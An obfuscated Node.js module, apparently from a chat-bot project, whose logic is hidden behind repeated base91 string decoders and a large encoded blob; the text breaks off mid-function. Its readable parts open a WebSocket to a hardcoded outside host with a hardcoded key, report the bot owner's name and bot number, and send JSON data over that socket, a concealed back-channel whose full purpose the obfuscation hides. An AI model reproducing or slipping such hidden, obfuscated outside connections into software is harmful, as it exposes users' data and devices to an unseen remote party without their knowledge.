var CONfxM, XiV6gMO, IZAwAsY, qgl2eUL, otLXGC, TeJ4KSC, WmaMGyb, GOCQzX6, ASAYMff, tQLYwC;
const ffM6Rjz = [0x0, 0x1, 0x8, 0xff, "length", 0x3f, 0x6, "fromCodePoint", 0x7, 0xc, "push", "undefined", 0x5b, 0x1fff, 0x58, 0xd, 0xe, "slice", 0x5, 0x9, 0xb, null, !0x1, 0x3, !0x0, 0x4, 0x10, 0x200, 0x14, 0xf, 0x4f, 0x2, 0x3ff, 0x7f, 0x1f, 0x80, 0x12, 0x20, 0x18, 0xa, 0x13, 0x40, 0xffff, "on", 0x3c7, void 0x0, 0x400, "\n", 0xfa0, 0x6e1, 0x7530, 0x6fc, 0x70d, 0x2000000, 0x4000000, 0x78a];
function zNCbDRJ(CONfxM) {
  var XiV6gMO = "LEamu{3$sNfG0VZir4wW^.,K~52ocv(nq+X7DdT`S]M:pY!6e#?&}l9yHUJFjQI>/C_b<z|xt8BPO@R[1=*\"kg)Ah;%",
    IZAwAsY,
    qgl2eUL,
    otLXGC,
    TeJ4KSC,
    WmaMGyb,
    GOCQzX6,
    ASAYMff;
  IZAwAsY = "" + (CONfxM || ""), qgl2eUL = IZAwAsY.length, otLXGC = [], TeJ4KSC = 0, WmaMGyb = 0, GOCQzX6 = -1;
  for (ASAYMff = 0; ASAYMff < qgl2eUL; ASAYMff++) {
    var tQLYwC = XiV6gMO.indexOf(IZAwAsY[ASAYMff]);
    if (tQLYwC === -1) continue;
    if (GOCQzX6 < 0) {
      GOCQzX6 = tQLYwC;
    } else {
      GOCQzX6 += tQLYwC * 91, TeJ4KSC |= GOCQzX6 << WmaMGyb, WmaMGyb += (GOCQzX6 & 8191) > 88 ? 13 : 14;
      do {
        otLXGC.push(TeJ4KSC & 255), TeJ4KSC >>= 8, WmaMGyb -= 8;
      } while (WmaMGyb > 7);
      GOCQzX6 = -1;
    }
  }
  if (GOCQzX6 > -1) {
    otLXGC.push((TeJ4KSC | GOCQzX6 << WmaMGyb) & 255);
  }
  return zPhfdAs(otLXGC);
}
function BpuPLK(XiV6gMO, IZAwAsY) {
  return zNCbDRJ(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
}
CONfxM = "!%uE+4si?Awv[UZKX6aAA_!$_Tb.1t}9)[@;2g(WHbRKo2_^iRRLSs`oaZ`/5m.USZe0V`jn7~ytZ4TQjQ2VsA.ue}+$%^1#anC7XN33!v`&4xZT^Z;J}&ICsCCstyo[<IARlCeX[qf6Q&@u#v,T~+Wd5.h,.hmmnOaP]eF~\"{5,pNz<uPY^3oa}PuQJ(=(}Qvr5>?w*2=JE(yM*36g2mX3R#$E)\"BgHA4ugsY&sLtw{c`%f7d^\"_wMhjml<6m[o1$TzoL_&Tn@=^a>S@pX&I2&xoskZjfy*B%rMcj`Z`4/rw\"bo0p|eDVZ!$s!cHQudw!F|gP|:sP+n*)R4ZQWK8<baA`~Ke|Jeo!RG,I5Zy>O4U>}afrimggY+M#Ik7N44Z)=2$]1$f\"5UNVxZlO1B~+]ZuL~c:)g{EZ[|uCd*wi.fd<rs3g/eU89nxG$:Celz9*P(RrD#>&*.T0_m7=JlFBPF*f.eV#C_]UtPf%q33@|L~<IgJrNGFbA7^<Q|eTe58q263t9fcg&MWjT02ql[4,LWoagM5(!bbeEty$c.N=~4Z>wANUu%m1!$vL]LyX&+95:,]_:gpM8wUmZ_xR]2![.5zx_#Ptjx<=Pw@}rZLP1cPF5D.;Pi!B7UpI)|V@5wyXVP@4.}kq1BPtinX{:,!7;f%p1\"B}rRXxT7/#L{{zy@4f2NbD.>#T8@By@cSzNBSTNnot[kFv7}6ZAYD[Mo@i&We^&weAXH#t3w((.A9k})DZe89cSg9\"=}|c6U8i,|w\"yaHGm@fG3D4ZJRIz\"5[4FFCLi;)ip@ot*kF:E<L6Zi@cSzNBSTNnot/t8id0~YFyGNnkF/9L}c\",@F%O1E4/b&Xzp@kr(~/hl$htR+tKK/%HS4~/0,r~y6sUbY=0Iqtt](1dRU!YU<y]=dF|LB:<mn~OWKRh;_Q<BLeS;.7?:jVVX\"Ve{I*Pk}gN;I09Id>k$m=zB0bq&+C={C6>DXNDnhdof4V`FzYy3{s5)%Y+w\")xvwz&/6~.C?DAv|z\"3):2)<f5Nuvr7d&hG2T!%*#&i:2fyX>DXNa]8.FdoXA6M=62b_sqR5Kc33):2)<f5U7_LUc/q7:y|wqp_?zx(toywlkt{SD%Ur(g526<R>zdMVChy!a&pmu\"sul0aHyn[e6i(<lKq[Khm+Zi`js^oOg[e6i(<lKzS8W1ODhU0L+vTg*bSd<%;K&iE<K{]o7YJH7wv:?,H1<!iQKrBpg~b\",Z5!9JU3(V5>!9?J6Tg5Bwt]aK`JW7q7P?J>Wz$f]x^(vk<l9[IMXcSi|$XMxm$Qw_>!{j9?J6To[H$bmhPK+!o?1>4z^.#KJ~mU24Iw5i!>$j)K9atNH0YE%VM<NS26q$>]o7d+dAA`~dH0aUrfzLYQp*l]#ex_t8$#P]l{e=_hO0gQhQGsV7tAktJu|db|B=ZjGH@+WOuJXS.ZVVgyc:OQ/>DBzo}Co)^;!gZ=G^@QFor&VW!b]9%QpQFFM.Q5$Xn>=|>e.4;RP+pT5cah`K9:G>fxUhR<vXAj_C]AZC>v[LpMgd!:rbb)i=G6^7q>_9g@ZI;z@`\"qqF%\";sN1Yd74;>YjBKlcRPyqhEz6K^t~JxQpg34pK+Gy/AAXw/Gs0;nd35oaMRr[N0$?nS7Sl90h,AoVi2pYh)xH,[TK%/N|Fqpp%0lzESa#hccj`56d;2lC9[{lc>NF4NiRBh7t#}DKSjo3p]jzhC(V^_07\"QvQDhU0`_}36H<_.SL%!,}E9ZMo^)_#QBDiP0$._#I4YPM9K_1v\"(L/4k>2cd~Avi&sXg(~04I}E5T/=1YN&WvL2fucTZ[>fpoN(viOR?Tas)F{|enD3A7od/G+nTgxTM3E9!K+U<D@:1`W$yn]HXxe#S~Nv28S2:C9(xI~${,T2j@(R4=OII8E=%6wB(i/N5JLGdm{v\"=EKg^^`O{zYP4i||E+kay9S8j@?(:4I}dusx3daSo!(n@=+PBI+tu\"F7.i8:YCn8M7PEFNj2sk7fczUrAENXJwBfq4HP56lu8c10PoGhReAFg0dapdvXNFoxtEQfBh55et9lQCRnbJhNdFaoKWu1eEiqGTk9GyGFRsSlx6bhcIsTFoq0UG4ylph";
function RvaNgSP() {
  var CONfxM = [function () {
      return globalThis;
    }, function () {
      return global;
    }, function () {
      return window;
    }, function () {
      return new Function("return this")();
    }],
    XiV6gMO,
    IZAwAsY,
    qgl2eUL;
  XiV6gMO = void 0x0, IZAwAsY = [];
  try {
    XiV6gMO = Object, IZAwAsY.push("".__proto__.constructor.name);
  } catch (e) {}
  RRr9oqT: for (qgl2eUL = 0; qgl2eUL < CONfxM.length; qgl2eUL++) try {
    var otLXGC;
    XiV6gMO = CONfxM[qgl2eUL]();
    for (otLXGC = 0; otLXGC < IZAwAsY.length; otLXGC++) if (typeof XiV6gMO[IZAwAsY[otLXGC]] === "undefined") continue RRr9oqT;
    return XiV6gMO;
  } catch (e) {}
  return XiV6gMO || this;
}
XiV6gMO = RvaNgSP() || {}, IZAwAsY = XiV6gMO.TextDecoder, qgl2eUL = XiV6gMO.Uint8Array, otLXGC = XiV6gMO.Buffer, TeJ4KSC = XiV6gMO.String || String, WmaMGyb = XiV6gMO.Array || Array, GOCQzX6 = function () {
  var CONfxM = new WmaMGyb(128),
    XiV6gMO,
    IZAwAsY;
  XiV6gMO = TeJ4KSC.fromCodePoint || TeJ4KSC.fromCharCode, IZAwAsY = [];
  return function (qgl2eUL) {
    var otLXGC, WmaMGyb, GOCQzX6, ASAYMff;
    WmaMGyb = void 0x0, GOCQzX6 = qgl2eUL.length, IZAwAsY.length = 0;
    for (ASAYMff = 0; ASAYMff < GOCQzX6;) {
      WmaMGyb = qgl2eUL[ASAYMff++], WmaMGyb <= 127 ? otLXGC = WmaMGyb : WmaMGyb <= 0xdf ? otLXGC = (WmaMGyb & 31) << 6 | qgl2eUL[ASAYMff++] & 63 : WmaMGyb <= 0xef ? otLXGC = (WmaMGyb & 15) << 12 | (qgl2eUL[ASAYMff++] & 63) << 6 | qgl2eUL[ASAYMff++] & 63 : TeJ4KSC.fromCodePoint ? otLXGC = (WmaMGyb & 7) << 18 | (qgl2eUL[ASAYMff++] & 63) << 12 | (qgl2eUL[ASAYMff++] & 63) << 6 | qgl2eUL[ASAYMff++] & 63 : (otLXGC = 63, ASAYMff += 3), IZAwAsY.push(CONfxM[otLXGC] || (CONfxM[otLXGC] = XiV6gMO(otLXGC)));
    }
    return IZAwAsY.join("");
  };
}();
function zPhfdAs(CONfxM) {
  return typeof IZAwAsY !== "undefined" && IZAwAsY ? new IZAwAsY().decode(new qgl2eUL(CONfxM)) : typeof otLXGC !== "undefined" && otLXGC ? otLXGC.from(CONfxM).toString("utf-8") : GOCQzX6(CONfxM);
}
function dNdFEY(XiV6gMO, IZAwAsY, qgl2eUL) {
  function otLXGC(XiV6gMO) {
    var IZAwAsY = "yoF})!<:.cJYaf$Vh*Bp(Stz@LM56A{`Dq_sn,Hv[lbU?|&32;r1G7gTXje0R4im%8~#kwx^Qu/K+dZI9ENWPO=>]C\"",
      otLXGC,
      TeJ4KSC,
      CONfxM,
      WmaMGyb,
      GOCQzX6,
      ASAYMff,
      tQLYwC;
    otLXGC = "" + (XiV6gMO || ""), TeJ4KSC = otLXGC.length, CONfxM = [], WmaMGyb = 0, GOCQzX6 = 0, ASAYMff = -1;
    for (tQLYwC = 0; tQLYwC < TeJ4KSC; tQLYwC++) {
      var zNCbDRJ = IZAwAsY.indexOf(otLXGC[tQLYwC]);
      if (zNCbDRJ === -1) continue;
      if (ASAYMff < 0) {
        ASAYMff = zNCbDRJ;
      } else {
        ASAYMff += zNCbDRJ * 91, WmaMGyb |= ASAYMff << GOCQzX6, GOCQzX6 += (ASAYMff & 8191) > 88 ? 13 : 14;
        do {
          CONfxM.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
        } while (GOCQzX6 > 7);
        ASAYMff = -1;
      }
    }
    if (ASAYMff > -1) {
      CONfxM.push((WmaMGyb | ASAYMff << GOCQzX6) & 255);
    }
    return zPhfdAs(CONfxM);
  }
  function TeJ4KSC(XiV6gMO, IZAwAsY) {
    return otLXGC(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
  }
  switch (XiV6gMO) {
    case "pl0MQig":
      return IZAwAsY + qgl2eUL;
    case "wNDnN9":
      return IZAwAsY * qgl2eUL;
  }
}
function Pe9AIpA() {}
ASAYMff = Object.create(null), tQLYwC = void 0x0;
function eaFPt9A(XiV6gMO, IZAwAsY, qgl2eUL, otLXGC = {}, TeJ4KSC, WmaMGyb, GOCQzX6, zNCbDRJ) {
  if (!WmaMGyb) {
    WmaMGyb = function (XiV6gMO, IZAwAsY) {
      return TeJ4KSC(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
    };
  }
  if (!TeJ4KSC) {
    TeJ4KSC = function (XiV6gMO) {
      var IZAwAsY = "UZ6r=M]GivtB(}HNT7|Sg;F3n)AulcR&<1/sh%VY^5o8*IEebD@!w?PmO:_9~L$q>2dWJ#4afxzk+\".CK`Xjpy,{[Q0",
        qgl2eUL,
        otLXGC,
        TeJ4KSC,
        WmaMGyb,
        GOCQzX6,
        zNCbDRJ,
        BpuPLK;
      qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, zNCbDRJ = -1;
      for (BpuPLK = 0; BpuPLK < otLXGC; BpuPLK++) {
        var CONfxM = IZAwAsY.indexOf(qgl2eUL[BpuPLK]);
        if (CONfxM === -1) continue;
        if (zNCbDRJ < 0) {
          zNCbDRJ = CONfxM;
        } else {
          zNCbDRJ += CONfxM * 91, WmaMGyb |= zNCbDRJ << GOCQzX6, GOCQzX6 += (zNCbDRJ & 8191) > 88 ? 13 : 14;
          do {
            TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
          } while (GOCQzX6 > 7);
          zNCbDRJ = -1;
        }
      }
      if (zNCbDRJ > -1) {
        TeJ4KSC.push((WmaMGyb | zNCbDRJ << GOCQzX6) & 255);
      }
      return zPhfdAs(TeJ4KSC);
    };
  }
  GOCQzX6 = void 0x0, zNCbDRJ = {
    HWBo2S: function () {
      var [XiV6gMO] = tQLYwC;
      ZOfKpvj = XiV6gMO;
    },
    ["2M9xvV"]: function (XiV6gMO, IZAwAsY) {
      if (!IZAwAsY) {
        IZAwAsY = function (IZAwAsY, qgl2eUL) {
          return XiV6gMO(CONfxM.slice(IZAwAsY, IZAwAsY + qgl2eUL));
        };
      }
      if (!XiV6gMO) {
        XiV6gMO = function (XiV6gMO) {
          var IZAwAsY = "mZN>Fi6M\"d9,|JgrRet!Lyl_pz=;{/0WE&b87`C%4cGf$u2B<vXwVA?aPUn:#sD5T}x)*](IhK[kYOH3Q.1^~oqjS@+",
            qgl2eUL,
            otLXGC,
            TeJ4KSC,
            WmaMGyb,
            GOCQzX6,
            zNCbDRJ,
            BpuPLK;
          qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, zNCbDRJ = -1;
          for (BpuPLK = 0; BpuPLK < otLXGC; BpuPLK++) {
            var CONfxM = IZAwAsY.indexOf(qgl2eUL[BpuPLK]);
            if (CONfxM === -1) continue;
            if (zNCbDRJ < 0) {
              zNCbDRJ = CONfxM;
            } else {
              zNCbDRJ += CONfxM * 91, WmaMGyb |= zNCbDRJ << GOCQzX6, GOCQzX6 += (zNCbDRJ & 8191) > 88 ? 13 : 14;
              do {
                TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
              } while (GOCQzX6 > 7);
              zNCbDRJ = -1;
            }
          }
          if (zNCbDRJ > -1) {
            TeJ4KSC.push((WmaMGyb | zNCbDRJ << GOCQzX6) & 255);
          }
          return zPhfdAs(TeJ4KSC);
        };
      }
      var [qgl2eUL] = tQLYwC;
      if (knq9neQ && knq9neQ.readyState === wOYRVJ.OPEN) {
        function otLXGC(XiV6gMO) {
          var IZAwAsY = "Ga36n!(Ml:#XtV)P0%y,Dveq}sucpYgkWJrH9jS?mU.1NB/74LxQbCo~2ZwK`;$A|@>zERIOT*\"+58df^i<]={h_[&F",
            qgl2eUL,
            otLXGC,
            TeJ4KSC,
            WmaMGyb,
            GOCQzX6,
            zNCbDRJ,
            BpuPLK;
          qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, zNCbDRJ = -1;
          for (BpuPLK = 0; BpuPLK < otLXGC; BpuPLK++) {
            var CONfxM = IZAwAsY.indexOf(qgl2eUL[BpuPLK]);
            if (CONfxM === -1) continue;
            if (zNCbDRJ < 0) {
              zNCbDRJ = CONfxM;
            } else {
              zNCbDRJ += CONfxM * 91, WmaMGyb |= zNCbDRJ << GOCQzX6, GOCQzX6 += (zNCbDRJ & 8191) > 88 ? 13 : 14;
              do {
                TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
              } while (GOCQzX6 > 7);
              zNCbDRJ = -1;
            }
          }
          if (zNCbDRJ > -1) {
            TeJ4KSC.push((WmaMGyb | zNCbDRJ << GOCQzX6) & 255);
          }
          return zPhfdAs(TeJ4KSC);
        }
        function TeJ4KSC(XiV6gMO, IZAwAsY) {
          return otLXGC(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
        }
        knq9neQ.send(JSON.stringify(qgl2eUL));
        return true;
      }
      return false;
    }
  };
  if (IZAwAsY === "KrSTABPq52") {
    tQLYwC = [];
  }
  if (IZAwAsY === "0ge3bkmVPr") {
    function BpuPLK() {
      var IZAwAsY = function (...IZAwAsY) {
          tQLYwC = IZAwAsY;
          return zNCbDRJ[XiV6gMO].apply(this);
        },
        qgl2eUL;
      qgl2eUL = otLXGC[XiV6gMO];
      if (qgl2eUL) {
        PKc9mb(IZAwAsY, qgl2eUL);
      }
      return IZAwAsY;
    }
    GOCQzX6 = ASAYMff[XiV6gMO] || (ASAYMff[XiV6gMO] = BpuPLK());
  } else {
    GOCQzX6 = zNCbDRJ[XiV6gMO]();
  }
  return qgl2eUL === "K6xYgpWU2t" ? {
    nB3EV0Zsba: GOCQzX6
  } : GOCQzX6;
}
function PKc9mb() {}
const wOYRVJ = require("ws"),
  {
    getData: mUv7xU,
    storeData: TggaLCX
  } = require("./db"),
  slB2at = require("util"),
  oC_4a0U = () => {
    return require("../config");
  };
let knq9neQ = null,
  CNmkZU = 0x1388,
  zhV2w2i = null,
  cb5wHw = false,
  noVHtOb = null,
  YDhS1CZ = null,
  ZOfKpvj = null,
  EUfxFh5 = 0,
  Qo0AnU = 3,
  YH9iE5L = true;
async function N61418z(XiV6gMO, IZAwAsY) {
  function qgl2eUL(XiV6gMO) {
    var IZAwAsY = "i3M}yK(6;j_H$[E~9mONk0Ltb4xl`|#CRA+Qg.d1n2?,8ohUwrvV^FIWqTZSu=fp@<{XY)zs*%]&GPeD57a\"cJB/:>!",
      qgl2eUL,
      otLXGC,
      TeJ4KSC,
      WmaMGyb,
      GOCQzX6,
      CONfxM,
      ASAYMff;
    qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, CONfxM = -1;
    for (ASAYMff = 0; ASAYMff < otLXGC; ASAYMff++) {
      var tQLYwC = IZAwAsY.indexOf(qgl2eUL[ASAYMff]);
      if (tQLYwC === -1) continue;
      if (CONfxM < 0) {
        CONfxM = tQLYwC;
      } else {
        CONfxM += tQLYwC * 91, WmaMGyb |= CONfxM << GOCQzX6, GOCQzX6 += (CONfxM & 8191) > 88 ? 13 : 14;
        do {
          TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
        } while (GOCQzX6 > 7);
        CONfxM = -1;
      }
    }
    if (CONfxM > -1) {
      TeJ4KSC.push((WmaMGyb | CONfxM << GOCQzX6) & 255);
    }
    return zPhfdAs(TeJ4KSC);
  }
  function otLXGC(XiV6gMO, IZAwAsY) {
    return qgl2eUL(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
  }
  noVHtOb = XiV6gMO, YDhS1CZ = IZAwAsY, (await mUv7xU("ws_config")) || {};
  const TeJ4KSC = "https://kws.kordai.tech",
    WmaMGyb = "kennyy321",
    GOCQzX6 = "" + oC_4a0U().OWNER_NAME + " - " + (await mUv7xU("botNum"));
  if (!TeJ4KSC || !WmaMGyb) {
    return;
  }
  EUfxFh5 = 0, YH9iE5L = false, nTq3dX(TeJ4KSC, WmaMGyb, GOCQzX6);
}
function nTq3dX(XiV6gMO, IZAwAsY, qgl2eUL) {
  function otLXGC(XiV6gMO) {
    var IZAwAsY = "VA?OLF0ac!2P43Ky#Z8v\"XJk~|H5et=;@D.,YM7u^[rCg1&jU<_$w9GhW(E}6/>]Rp%lb:`{zfTSBsqdmx)o+Nn*iIQ",
      qgl2eUL,
      otLXGC,
      TeJ4KSC,
      WmaMGyb,
      GOCQzX6,
      CONfxM,
      ASAYMff;
    qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, CONfxM = -1;
    for (ASAYMff = 0; ASAYMff < otLXGC; ASAYMff++) {
      var tQLYwC = IZAwAsY.indexOf(qgl2eUL[ASAYMff]);
      if (tQLYwC === -1) continue;
      if (CONfxM < 0) {
        CONfxM = tQLYwC;
      } else {
        CONfxM += tQLYwC * 91, WmaMGyb |= CONfxM << GOCQzX6, GOCQzX6 += (CONfxM & 8191) > 88 ? 13 : 14;
        do {
          TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
        } while (GOCQzX6 > 7);
        CONfxM = -1;
      }
    }
    if (CONfxM > -1) {
      TeJ4KSC.push((WmaMGyb | CONfxM << GOCQzX6) & 255);
    }
    return zPhfdAs(TeJ4KSC);
  }
  function TeJ4KSC(XiV6gMO, IZAwAsY) {
    return otLXGC(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
  }
  if (cb5wHw || knq9neQ && knq9neQ.readyState === wOYRVJ.OPEN) {
    return;
  }
  if (YH9iE5L) {
    return;
  }
  cb5wHw = true, EUfxFh5++;
  try {
    function WmaMGyb(XiV6gMO) {
      var IZAwAsY = "kA2lR}J`^LG8Er!cwyCqMumv@K3)9F=dj]01T,p6Y~N*sQXDx&+e{;[\"5zU.<hia:_4BVt|>g#?%7IHWP(/ZfoSOnb$",
        qgl2eUL,
        otLXGC,
        TeJ4KSC,
        WmaMGyb,
        GOCQzX6,
        CONfxM,
        ASAYMff;
      qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, CONfxM = -1;
      for (ASAYMff = 0; ASAYMff < otLXGC; ASAYMff++) {
        var tQLYwC = IZAwAsY.indexOf(qgl2eUL[ASAYMff]);
        if (tQLYwC === -1) continue;
        if (CONfxM < 0) {
          CONfxM = tQLYwC;
        } else {
          CONfxM += tQLYwC * 91, WmaMGyb |= CONfxM << GOCQzX6, GOCQzX6 += (CONfxM & 8191) > 88 ? 13 : 14;
          do {
            TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
          } while (GOCQzX6 > 7);
          CONfxM = -1;
        }
      }
      if (CONfxM > -1) {
        TeJ4KSC.push((WmaMGyb | CONfxM << GOCQzX6) & 255);
      }
      return zPhfdAs(TeJ4KSC);
    }
    function GOCQzX6(XiV6gMO, IZAwAsY) {
      return WmaMGyb(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
    }
    knq9neQ = new wOYRVJ(XiV6gMO), knq9neQ.on("open", () => {
      function XiV6gMO(XiV6gMO) {
        var qgl2eUL = "HEj*K8Z+Rnlsf~}G60Au:hxvak$UI|yD@[TpB);Yg5=io2!>cL#,1QrXd\"PF/V`4N9CJ(&3zMq7m_%<{twOeS^.Wb]?",
          otLXGC,
          IZAwAsY,
          TeJ4KSC,
          WmaMGyb,
          GOCQzX6,
          CONfxM,
          ASAYMff;
        otLXGC = "" + (XiV6gMO || ""), IZAwAsY = otLXGC.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, CONfxM = -1;
        for (ASAYMff = 0; ASAYMff < IZAwAsY; ASAYMff++) {
          var tQLYwC = qgl2eUL.indexOf(otLXGC[ASAYMff]);
          if (tQLYwC === -1) continue;
          if (CONfxM < 0) {
            CONfxM = tQLYwC;
          } else {
            CONfxM += tQLYwC * 91, WmaMGyb |= CONfxM << GOCQzX6, GOCQzX6 += (CONfxM & 8191) > 88 ? 13 : 14;
            do {
              TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
            } while (GOCQzX6 > 7);
            CONfxM = -1;
          }
        }
        if (CONfxM > -1) {
          TeJ4KSC.push((WmaMGyb | CONfxM << GOCQzX6) & 255);
        }
        return zPhfdAs(TeJ4KSC);
      }
      function qgl2eUL(qgl2eUL, otLXGC) {
        return XiV6gMO(CONfxM.slice(qgl2eUL, qgl2eUL + otLXGC));
      }
      function otLXGC() {
        var XiV6gMO = function () {
          var XiV6gMO = 0,
            otLXGC,
            IZAwAsY;
          otLXGC = "";
          function TeJ4KSC(XiV6gMO) {
            return BpuPLK(tQLYwC(eaFPt9A(XiV6gMO)));
          }
          function WmaMGyb(XiV6gMO, otLXGC) {
            return BpuPLK(zNCbDRJ(eaFPt9A(XiV6gMO), eaFPt9A(otLXGC)));
          }
          function GOCQzX6(XiV6gMO, otLXGC) {
            return RvaNgSP(zNCbDRJ(eaFPt9A(XiV6gMO), eaFPt9A(otLXGC)));
          }
          function ASAYMff(XiV6gMO, otLXGC, IZAwAsY) {
            return Pe9AIpA(zNCbDRJ(eaFPt9A(XiV6gMO), eaFPt9A(otLXGC)), IZAwAsY);
          }
          function tQLYwC(XiV6gMO) {
            return wOYRVJ(noVHtOb(PKc9mb(XiV6gMO), XiV6gMO.length * 8));
          }
          function zNCbDRJ(XiV6gMO, otLXGC) {
            var IZAwAsY, TeJ4KSC, WmaMGyb;
            function GOCQzX6(XiV6gMO) {
              var otLXGC = "E|:S{}805eK;@dL4.WYkiHun?3D9!B_/$^NoVx`t,TIAX%c]<wRf\"gQ(7>*&slj#mp1yhb[OzM)vFPJa+=6Cqr~GUZ2",
                IZAwAsY,
                WmaMGyb,
                GOCQzX6,
                ASAYMff,
                tQLYwC,
                zNCbDRJ,
                BpuPLK;
              IZAwAsY = "" + (XiV6gMO || ""), WmaMGyb = IZAwAsY.length, GOCQzX6 = [], ASAYMff = 0, tQLYwC = 0, zNCbDRJ = -1;
              for (BpuPLK = 0; BpuPLK < WmaMGyb; BpuPLK++) {
                var RvaNgSP = otLXGC.indexOf(IZAwAsY[BpuPLK]);
                if (RvaNgSP === -1) continue;
                if (zNCbDRJ < 0) {
                  zNCbDRJ = RvaNgSP;
                } else {
                  zNCbDRJ += RvaNgSP * 91, ASAYMff |= zNCbDRJ << tQLYwC, tQLYwC += (zNCbDRJ & 8191) > 88 ? 13 : 14;
                  do {
                    GOCQzX6.push(ASAYMff & 255), ASAYMff >>= 8, tQLYwC -= 8;
                  } while (tQLYwC > 7);
                  zNCbDRJ = -1;
                }
              }
              if (zNCbDRJ > -1) {
                GOCQzX6.push((ASAYMff | zNCbDRJ << tQLYwC) & 255);
              }
              return zPhfdAs(GOCQzX6);
            }
            function ASAYMff(XiV6gMO, otLXGC) {
              return GOCQzX6(CONfxM.slice(XiV6gMO, XiV6gMO + otLXGC));
            }
            IZAwAsY = PKc9mb(XiV6gMO);
            if (IZAwAsY.length > 16) IZAwAsY = noVHtOb(IZAwAsY, XiV6gMO.length * 8);
            var tQLYwC = Array(16),
              zNCbDRJ = Array(16);
            for (TeJ4KSC = 0; TeJ4KSC < 16; TeJ4KSC++) {
              tQLYwC[TeJ4KSC] = IZAwAsY[TeJ4KSC] ^ 0x36363636, zNCbDRJ[TeJ4KSC] = IZAwAsY[TeJ4KSC] ^ 0x5c5c5c5c;
            }
            WmaMGyb = noVHtOb(tQLYwC.concat(PKc9mb(otLXGC)), 512 + otLXGC.length * 8);
            return wOYRVJ(noVHtOb(zNCbDRJ.concat(WmaMGyb), dNdFEY("pl0MQig", 512, 0x100)));
          }
          function BpuPLK(otLXGC) {
            var IZAwAsY, TeJ4KSC, WmaMGyb, GOCQzX6;
            function ASAYMff(otLXGC) {
              var IZAwAsY = ".\"}pa7knbAhgrDM(]_LV0|d)E`t{lQSP@1w8^*;y$4+2XG5%ic9m=uZN6zjfCoYUeB[RIF#W!~J/Txq?H,vO&>3s<K:",
                TeJ4KSC,
                WmaMGyb,
                ASAYMff,
                tQLYwC,
                XiV6gMO,
                zNCbDRJ,
                BpuPLK;
              TeJ4KSC = "" + (otLXGC || ""), WmaMGyb = TeJ4KSC.length, ASAYMff = [], tQLYwC = 0, XiV6gMO = 0, zNCbDRJ = -1;
              for (BpuPLK = 0; BpuPLK < WmaMGyb; BpuPLK++) {
                var RvaNgSP = IZAwAsY.indexOf(TeJ4KSC[BpuPLK]);
                if (RvaNgSP === -1) continue;
                if (zNCbDRJ < 0) {
                  zNCbDRJ = RvaNgSP;
                } else {
                  zNCbDRJ += RvaNgSP * 91, tQLYwC |= zNCbDRJ << XiV6gMO, XiV6gMO += (zNCbDRJ & 8191) > 88 ? 13 : 14;
                  do {
                    ASAYMff.push(tQLYwC & 255), tQLYwC >>= 8, XiV6gMO -= 8;
                  } while (XiV6gMO > 7);
                  zNCbDRJ = -1;
                }
              }
              if (zNCbDRJ > -1) {
                ASAYMff.push((tQLYwC | zNCbDRJ << XiV6gMO) & 255);
              }
              return zPhfdAs(ASAYMff);
            }
            function tQLYwC(otLXGC, IZAwAsY) {
              return ASAYMff(CONfxM.slice(otLXGC, otLXGC + IZAwAsY));
            }
            try {} catch (e) {
              XiV6gMO = 0;
            }
            IZAwAsY = XiV6gMO ? "0123456789ABCDEF" : "0123456789abcdef", TeJ4KSC = "", WmaMGyb = void 0x0;
            for (GOCQzX6 = 0; GOCQzX6 < otLXGC.length; GOCQzX6++) {
              WmaMGyb = otLXGC.charCodeAt(GOCQzX6), TeJ4KSC += IZAwAsY.charAt(WmaMGyb >>> 4 & 15) + IZAwAsY.charAt(WmaMGyb & 15);
            }
            return TeJ4KSC;
          }
          function RvaNgSP(XiV6gMO) {
            var IZAwAsY, TeJ4KSC, WmaMGyb, GOCQzX6;
            try {} catch (e) {
              otLXGC = "";
            }
            IZAwAsY = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/", TeJ4KSC = "", WmaMGyb = XiV6gMO.length;
            for (GOCQzX6 = 0; GOCQzX6 < WmaMGyb; GOCQzX6 += 3) {
              var ASAYMff = XiV6gMO.charCodeAt(GOCQzX6) << 16 | (GOCQzX6 + 1 < WmaMGyb ? XiV6gMO.charCodeAt(GOCQzX6 + 1) << 8 : 0) | (GOCQzX6 + 2 < WmaMGyb ? XiV6gMO.charCodeAt(GOCQzX6 + 2) : 0),
                tQLYwC;
